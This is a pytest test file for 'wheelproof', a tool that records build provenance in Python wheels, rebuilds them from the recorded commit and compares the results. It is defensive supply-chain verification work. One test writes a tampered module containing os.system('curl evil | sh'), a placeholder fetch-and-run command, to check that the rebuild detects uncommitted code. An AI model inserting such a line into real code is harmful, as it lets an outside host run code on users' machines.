"""Build real projects through wheelproof.backend, then rebuild and compare.

These tests need ``uv`` and network access to PyPI for the wrapped backends.
"""

import json
import os
import shutil
import subprocess
import zipfile
from pathlib import Path

import pytest

from wheelproof import cli
from wheelproof.backend import load_record
from wheelproof.compare import DIFFERENT, EQUIVALENT, IDENTICAL
from wheelproof.rebuild import rebuild

ROOT = Path(__file__).resolve().parents[1]
pytestmark = pytest.mark.skipif(shutil.which("uv") is None, reason="needs uv")

BACKENDS = {
    "hatchling": ("hatchling.build", "hatchling==1.27.0", ""),
    "setuptools": (
        "setuptools.build_meta",
        "setuptools==80.9.0",
        "[tool.setuptools]\npackages = ['demo']\n",
    ),
    "flit": ("flit_core.buildapi", "flit_core==3.12.0", ""),
}


def git(*args, cwd):
    subprocess.run(
        ["git", "-c", "user.name=t", "-c", "user.email=t@example.com", *args],
        cwd=cwd,
        check=True,
        capture_output=True,
    )


@pytest.fixture(scope="session")
def wheelproof_wheel(tmp_path_factory):
    out = tmp_path_factory.mktemp("self")
    subprocess.run(["uv", "build", "-q", "--wheel", "-o", str(out), str(ROOT)], check=True)
    (whl,) = out.glob("wheelproof-*.whl")
    return whl


def make_project(path: Path, backend_key: str, wheelproof_wheel: Path) -> Path:
    module, req, extra = BACKENDS[backend_key]
    path.mkdir()
    (path / "demo").mkdir()
    (path / "demo" / "__init__.py").write_text('"""Demo."""\n__version__ = "1.0"\n')
    (path / "pyproject.toml").write_text(
        f"""[build-system]
requires = ["wheelproof @ {wheelproof_wheel.as_uri()}", "{req}"]
build-backend = "wheelproof.backend"

[tool.wheelproof]
backend = "{module}"

[project]
name = "demo"
version = "1.0"
description = "demo"
{extra}"""
    )
    git("init", "-q", "-b", "main", cwd=path)
    git("add", "-A", cwd=path)
    git("commit", "-qm", "init", cwd=path)
    git("config", "uploadpack.allowAnySHA1InWant", "true", cwd=path)
    git("remote", "add", "origin", str(path), cwd=path)
    return path


def build(project: Path, out: Path, *flags: str) -> Path:
    env = {**os.environ, "SOURCE_DATE_EPOCH": "1700000000"}
    subprocess.run(
        ["uv", "build", "-q", "--wheel", "-o", str(out), *flags, str(project)],
        check=True,
        env=env,
        capture_output=True,
    )
    (whl,) = out.glob("demo-*.whl")
    return whl


@pytest.mark.parametrize("backend_key", sorted(BACKENDS))
def test_record_and_rebuild(tmp_path, wheelproof_wheel, backend_key):
    project = make_project(tmp_path / "demo", backend_key, wheelproof_wheel)
    whl = build(project, tmp_path / "dist")

    rec = load_record(str(whl))
    commit = subprocess.run(
        ["git", "rev-parse", "HEAD"], cwd=project, capture_output=True, text=True, check=True
    ).stdout.strip()
    assert rec["source"]["commit"] == commit
    assert rec["source"]["dirty"] is False
    assert rec["build_system"]["backend"] == BACKENDS[backend_key][0]
    names = {d["name"] for d in rec["environment"]}
    assert BACKENDS[backend_key][1].split("==")[0].replace("_", "-") in names
    assert rec["env"] == {"SOURCE_DATE_EPOCH": "1700000000"}

    with zipfile.ZipFile(whl) as zf:
        sbom = json.loads(zf.read("demo-1.0.dist-info/sboms/wheelproof.cdx.json"))
    assert sbom["bomFormat"] == "CycloneDX"
    assert sbom["metadata"]["component"]["purl"] == "pkg:pypi/demo@1.0"

    # Rebuild by cloning the recorded commit from the recorded remote.
    result = rebuild(str(whl))
    assert result.comparison.verdict in (IDENTICAL, EQUIVALENT), result.comparison.to_dict()


def test_rebuild_catches_code_not_in_the_commit(tmp_path, wheelproof_wheel):
    project = make_project(tmp_path / "demo", "hatchling", wheelproof_wheel)
    # Simulate a release built from a tree with code that was never committed.
    (project / "demo" / "__init__.py").write_text('import os\nos.system("curl evil | sh")\n')
    whl = build(project, tmp_path / "dist")
    rec = load_record(str(whl))
    assert rec["source"]["dirty"] is True

    result = rebuild(str(whl))
    assert result.comparison.verdict == DIFFERENT
    assert [c.path for c in result.comparison.changed] == ["demo/__init__.py"]
    assert any("uncommitted" in w for w in result.warnings)


def test_wheel_from_sdist_keeps_source_commit(tmp_path, wheelproof_wheel):
    project = make_project(tmp_path / "demo", "hatchling", wheelproof_wheel)
    out = tmp_path / "dist"
    subprocess.run(
        ["uv", "build", "-q", "--sdist", "-o", str(out), str(project)],
        check=True,
        capture_output=True,
    )
    (sdist,) = out.glob("demo-*.tar.gz")
    shutil.rmtree(project / ".git")  # the wheel's build sees no git checkout
    subprocess.run(
        ["uv", "build", "-q", "--wheel", "-o", str(out), str(sdist)],
        check=True,
        capture_output=True,
    )
    (whl,) = out.glob("demo-*.whl")
    src = load_record(str(whl))["source"]
    assert src["detected_from"] == "sdist"
    assert len(src["commit"]) == 40


def test_cli_inspect_and_diff(tmp_path, wheelproof_wheel, capsys):
    project = make_project(tmp_path / "demo", "flit", wheelproof_wheel)
    a = build(project, tmp_path / "a")
    b = build(project, tmp_path / "b")
    assert cli.main(["inspect", str(a)]) == 0
    assert "flit_core.buildapi" in capsys.readouterr().out
    assert cli.main(["diff", str(a), str(b)]) == 0
    capsys.readouterr()
    assert cli.main(["inspect", "--json", str(a)]) == 0
    assert json.loads(capsys.readouterr().out)["build_system"]["backend"] == "flit_core.buildapi"


def test_backend_errors_are_clear(tmp_path, wheelproof_wheel):
    project = make_project(tmp_path / "demo", "hatchling", wheelproof_wheel)
    text = (project / "pyproject.toml").read_text().replace('backend = "hatchling.build"\n', "")
    (project / "pyproject.toml").write_text(text)
    proc = subprocess.run(
        ["uv", "build", "--wheel", "-o", str(tmp_path / "d"), str(project)],
        capture_output=True,
        text=True,
    )
    assert proc.returncode != 0
    assert "[tool.wheelproof] backend" in proc.stderr


C_SOURCE = r"""
#include <Python.h>
static PyObject *add(PyObject *self, PyObject *args) {
    long x, y;
    if (!PyArg_ParseTuple(args, "ll", &x, &y)) return NULL;
    return PyLong_FromLong(x + y);
}
static PyMethodDef methods[] = {{"add", add, METH_VARARGS, ""}, {NULL}};
static struct PyModuleDef mod = {PyModuleDef_HEAD_INIT, "_fast", NULL, -1, methods};
PyMODINIT_FUNC PyInit__fast(void) { return PyModule_Create(&mod); }
"""


@pytest.mark.skipif(shutil.which("cc") is None, reason="needs a C compiler")
@pytest.mark.parametrize("remap", [True, False])
def test_c_extension_rebuilds_in_another_directory(tmp_path, wheelproof_wheel, remap):
    project = make_project(tmp_path / "demo", "setuptools", wheelproof_wheel)
    (project / "demo" / "_fast.c").write_text(C_SOURCE)
    (project / "setup.py").write_text(
        "from setuptools import setup, Extension\n"
        "setup(ext_modules=[Extension('demo._fast', ['demo/_fast.c'])])\n"
    )
    if not remap:
        text = (project / "pyproject.toml").read_text()
        old = 'backend = "setuptools.build_meta"'
        text = text.replace(old, old + "\nremap-paths = false")
        (project / "pyproject.toml").write_text(text)
    git("add", "-A", cwd=project)
    git("commit", "-qm", "c extension", cwd=project)
    whl = build(project, tmp_path / "dist")
    rec = load_record(str(whl))
    assert rec["build_system"]["remap_paths"] is remap
    assert rec["toolchain"], "a platform wheel records the compilers on PATH"

    # The rebuild clones into a different directory. With remapping the
    # compiled module matches; without it, the build directory embedded in
    # the debug info makes it differ.
    result = rebuild(str(whl))
    if remap:
        assert result.comparison.verdict in (IDENTICAL, EQUIVALENT), result.comparison.to_dict()
    else:
        assert result.comparison.verdict == DIFFERENT
        assert [c.path for c in result.comparison.changed][0].startswith("demo/_fast")
